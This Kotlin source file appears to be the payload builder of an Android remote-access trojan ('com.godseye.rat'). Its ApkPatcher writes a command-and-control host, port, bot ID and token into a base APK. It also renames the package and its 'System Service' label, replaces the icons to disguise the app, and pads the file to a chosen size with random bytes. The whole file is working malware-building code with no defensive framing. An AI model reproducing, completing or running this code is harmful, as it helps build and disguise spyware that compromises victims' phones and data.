package com.godseye.generator

import java.io.File
import java.io.FileOutputStream
import java.util.zip.CRC32
import java.util.zip.ZipEntry
import java.util.zip.ZipInputStream
import java.util.zip.ZipOutputStream

data class PatchSpec(
    val c2Host: String, val c2Port: Int, val botId: String,
    val genId: String, val tokenHash: String, val appLabel: String,
    val pkgName: String, val scheme: String, val iconSet: Map<String, ByteArray>,
    val targetSizeBytes: Long = 0L,
    val versionName: String = "1.0",
    val versionCode: Int    = 1
)

object ApkPatcher {

    fun patch(baseApk: ByteArray, spec: PatchSpec, workDir: File): ByteArray {
        val cfgJson = """{"c2_host":"${spec.c2Host}","c2_port":${spec.c2Port},"bot_id":"${spec.botId}","gen_id":"${spec.genId}","token_hash":"${spec.tokenHash}","scheme":"${spec.scheme}","path":"/ws"}"""
        val cfgBytes = cfgJson.toByteArray(Charsets.UTF_8)

        val out = File(workDir, "patched_${System.currentTimeMillis()}.apk").apply { delete() }

        ZipInputStream(baseApk.inputStream()).use { zin ->
            ZipOutputStream(FileOutputStream(out)).use { zout ->
                var e = zin.nextEntry
                while (e != null) {
                    val name = e.name
                    var data = zin.readBytes()

                    // ── config.json ───────────────────────────────────
                    if (name == "assets/config.json") {
                        data = cfgBytes
                    }

                    // ── strings.xml — app label ───────────────────────
                    if (name.endsWith("values/strings.xml") && spec.appLabel.isNotBlank()) {
                        var s = data.toString(Charsets.UTF_8)
                        s = s.replace(Regex("""(<string name="app_name">)[^<]*(</string>)""")) {
                            "${it.groupValues[1]}${spec.appLabel}${it.groupValues[2]}"
                        }
                        s = s.replace("__APP_NAME__", spec.appLabel)
                        s = s.replace("System Service", spec.appLabel)
                        data = s.toByteArray(Charsets.UTF_8)
                    }

                    // ── AndroidManifest — pkg + label + version ────────
                    if (name == "AndroidManifest.xml") {
                        data = patchManifest(data, spec)
                    }

                    // ── Icons — match by bucket prefix ────────────────
                    // IconForge keys: "res/mipmap-mdpi" (no trailing slash)
                    // ZIP entries:    "res/mipmap-mdpi-v4/ic_launcher.png"
                    // Match: name starts with key + "-" (e.g. "res/mipmap-mdpi-v4")
                    if (name.endsWith(".png") && spec.iconSet.isNotEmpty()) {
                        val matchingIcon = spec.iconSet.entries.firstOrNull { (bucket, _) ->
                            name.startsWith("$bucket-") || name.startsWith("$bucket/")
                        }?.value
                        if (matchingIcon != null) data = matchingIcon
                    }

                    writeEntry(zout, name, data, e)
                    zin.closeEntry()
                    e = zin.nextEntry
                }

                // ── Size padding — valid STORED ZIP entry ─────────────
                if (spec.targetSizeBytes > 0) {
                    val current = out.length()
                    val needed  = spec.targetSizeBytes - current - 2048
                    if (needed > 0) {
                        val cap      = needed.coerceAtMost(499L * 1024L * 1024L)
                        val padBytes = generatePad(cap)
                        val pe = ZipEntry("assets/pad.bin")
                        pe.method = ZipEntry.STORED
                        pe.size   = padBytes.size.toLong()
                        pe.crc    = crc32(padBytes)
                        zout.putNextEntry(pe)
                        zout.write(padBytes)
                        zout.closeEntry()
                    }
                }
            }
        }

        return out.readBytes().also { out.delete() }
    }

    // ── Binary AXML patch — replace pkg + label + version ────────────

    private fun patchManifest(data: ByteArray, spec: PatchSpec): ByteArray {
        var patched = data

        // Package name
        if (spec.pkgName.isNotBlank()) {
            patched = replaceUtf16(patched, "com.godseye.rat", spec.pkgName)
        }
        // App label
        if (spec.appLabel.isNotBlank()) {
            patched = replaceUtf16(patched, "System Service", spec.appLabel)
            patched = replaceUtf16(patched, "__APP_NAME__",   spec.appLabel)
        }
        // Version name — appears as UTF-16LE string in AXML string pool
        if (spec.versionName != "1.0") {
            patched = replaceUtf16(patched, "1.0", spec.versionName)
        }

        return patched
    }

    private fun replaceUtf16(data: ByteArray, find: String, replace: String): ByteArray {
        val findBytes    = find.toByteArray(Charsets.UTF_16LE)
        val replaceBytes = replace.toByteArray(Charsets.UTF_16LE)
        val result       = java.io.ByteArrayOutputStream(data.size + 32)
        var i = 0
        while (i < data.size) {
            if (i + findBytes.size <= data.size &&
                data.copyOfRange(i, i + findBytes.size).contentEquals(findBytes)) {
                val slot = ByteArray(findBytes.size)
                val len  = minOf(replaceBytes.size, findBytes.size)
                replaceBytes.copyInto(slot, 0, 0, len)
                result.write(slot)
                i += findBytes.size
            } else {
                result.write(data[i].toInt())
                i++
            }
        }
        return result.toByteArray()
    }

    private fun writeEntry(zout: ZipOutputStream, name: String, data: ByteArray, orig: ZipEntry) {
        val entry = ZipEntry(name)
        if (orig.method == ZipEntry.STORED || name == "resources.arsc" || name.endsWith(".so")) {
            entry.method = ZipEntry.STORED
            entry.size   = data.size.toLong()
            entry.crc    = crc32(data)
        } else {
            entry.method = ZipEntry.DEFLATED
        }
        zout.putNextEntry(entry)
        zout.write(data)
        zout.closeEntry()
    }

    private fun generatePad(size: Long): ByteArray {
        val buf   = ByteArray(size.toInt())
        var state = System.nanoTime() or 1L
        var i     = 0
        while (i < buf.size) {
            state = state xor (state shl 13)
            state = state xor (state ushr 7)
            state = state xor (state shl 17)
            val chunk = minOf(8, buf.size - i)
            for (b in 0 until chunk) buf[i++] = ((state ushr (b * 8)) and 0xFF).toByte()
        }
        return buf
    }

    private fun crc32(b: ByteArray): Long { val c = CRC32(); c.update(b); return c.value }
}
